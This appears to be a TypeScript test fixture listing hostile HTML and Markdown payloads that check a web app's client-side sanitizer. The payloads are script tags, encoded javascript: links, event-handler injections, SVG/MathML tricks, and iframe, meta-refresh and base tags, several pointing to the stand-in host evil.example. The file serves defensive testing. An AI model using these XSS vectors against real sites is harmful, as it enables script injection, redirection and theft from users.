/**
 * Code in the payloads. It marks the document instead of calling a global, because
 * jsdom compiles inline handlers in its own realm. A test fails if the mark appears.
 */
export const XSS_MARK = "xssHit";
const hit = `document.documentElement.dataset.${XSS_MARK}=1`;

export function xssRan(): boolean {
  return document.documentElement.dataset[XSS_MARK] !== undefined;
}

const SCRIPT_TAGS: readonly string[] = [
  `<script>${hit}</script>`,
  `<p>a<script>${hit}</script>b</p>`,
  `<SCRIPT SRC=https://evil.example/x.js></SCRIPT>`,
  `<scr<script>ipt>${hit}</script>`,
  `<pre><code></code><script>${hit}</script></code></pre>`,
];

const DANGEROUS_SCHEMES_AND_LINKS: readonly string[] = [
  `<a href="javascript:${hit}">x</a>`,
  `<a href="JaVaScRiPt:${hit}">x</a>`,
  `<a href=" javascript:${hit}">x</a>`,
  `<a href="java&#x09;script:${hit}">x</a>`,
  `<a href="javascript&#58;${hit}">x</a>`,
  `<a href="&#x6A;avascript:${hit}">x</a>`,
  `<a href="vbscript:msgbox(1)">x</a>`,
  `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>`,
  `<a href="data:text/html,<script>${hit}</script>">x</a>`,
  `<a href="file:///etc/passwd">x</a>`,
  `<a href="http://plain-http.example">x</a>`,
  `<a href="//evil.example">x</a>`,
  `<a href="/admin">x</a>`,
  `<a href="/tickets/SEC-INC-48213/../../admin">x</a>`,
  `<a href="/tickets/SEC-INC-48213&#10;">x</a>`,
  `<a href="/users/rkeller?next=https://evil.example">x</a>`,
  `<a href="https://user:pw@evil.example">x</a>`,
  `<a href="https://ok.example/\\@evil.example">x</a>`,
];

const IMAGE_ONERROR: readonly string[] = [
  `<img src=x onerror="${hit}">`,
  `<img src="x" onerror="${hit}"/>`,
  `<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">`,
  `<p><img src=x onerror=${hit}></p>`,
];

const SVG_AND_MATHML: readonly string[] = [
  `<svg onload="${hit}"></svg>`,
  `<svg><script>${hit}</script></svg>`,
  `<svg><a xlink:href="javascript:${hit}"><text>x</text></a></svg>`,
  `<svg><animate onbegin="${hit}" attributeName=x dur=1s></svg>`,
  `<svg><foreignObject><img src=x onerror="${hit}"></foreignObject></svg>`,
  `<math><mi xlink:href="javascript:${hit}">x</mi></math>`,
  `<math><mtext><table><mglyph><style><img src=x onerror="${hit}"></style></mglyph></table></mtext></math>`,
];

const ATTRIBUTE_INJECTION: readonly string[] = [
  `<a href="/tickets/SEC-INC-48213" onclick="${hit}" class="ref ref-ticket">SEC-INC-48213</a>`,
  `<a href="https://ok.example" onmouseover="${hit}">x</a>`,
  `<a href="https://ok.example&quot; onmouseover=&quot;${hit}">x</a>`,
  `<p style="background:url(javascript:${hit})">x</p>`,
  `<td style="text-align:left;background:url(javascript:${hit})">x</td>`,
  `<p id="cookie" name="cookie" title="x" lang="en" data-x="1" aria-label="y">t</p>`,
  `<form id="ticketForm"><input name="action"></form>`,
  `<input type="text" value="x" autofocus onfocus="${hit}">`,
  `<input type="image" src="x" onerror="${hit}">`,
  `<a class="ref evil" href="/tickets/SEC-INC-48213">x</a>`,
  `<code class="language-js x-evil">x</code>`,
  `<ol start="1 onmouseover=${hit}"><li>x</li></ol>`,
];

const OTHER_HTML_VECTORS: readonly string[] = [
  `<iframe src="https://evil.example"></iframe>`,
  `<iframe srcdoc="<script>${hit}</script>"></iframe>`,
  `<object data="https://evil.example/x.swf"></object>`,
  `<embed src="https://evil.example/x.swf">`,
  `<body onload="${hit}">`,
  `<style>body{background:url(javascript:${hit})}</style>`,
  `<link rel="stylesheet" href="https://evil.example/x.css">`,
  `<meta http-equiv="refresh" content="0;url=https://evil.example">`,
  `<base href="https://evil.example/">`,
  `<details open ontoggle="${hit}"><summary>x</summary></details>`,
  `<video><source onerror="${hit}"></video>`,
  `<template><img src=x onerror="${hit}"></template>`,
  `<noscript><p title="</noscript><img src=x onerror=${hit}>"></noscript>`,
  `<!-- --><script>${hit}</script> -->`,
  `<![CDATA[<script>${hit}</script>]]>`,
];

/**
 * Hostile HTML as if `ActivityEntry.html` or a preview had been tampered with: the XSS
 * payloads for the client side (NFR-11). VS-014's suite proves the server renders them
 * inert; here the web app must stay inert even if the server HTML were hostile. VS-042
 * runs the same payloads in a real browser with Playwright.
 */
export const HOSTILE_HTML: readonly string[] = [
  ...SCRIPT_TAGS,
  ...DANGEROUS_SCHEMES_AND_LINKS,
  ...IMAGE_ONERROR,
  ...SVG_AND_MATHML,
  ...ATTRIBUTE_INJECTION,
  ...OTHER_HTML_VECTORS,
];

/** Markdown payloads from VS-014's suite, sent as text (an entry without `html`). */
export const MARKDOWN_PAYLOADS: readonly string[] = [
  `<script>${hit}</script>`,
  `[click](javascript:${hit})`,
  `[click](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)`,
  `<img src=x onerror=${hit}>`,
  `![x](x onerror=${hit})`,
  `<svg onload=${hit}>`,
  `<a href=javascript:${hit}>x</a>`,
  `- [ ] <img src=x onerror=${hit}>`,
  `SEC-INC-48213<script>${hit}</script>`,
];
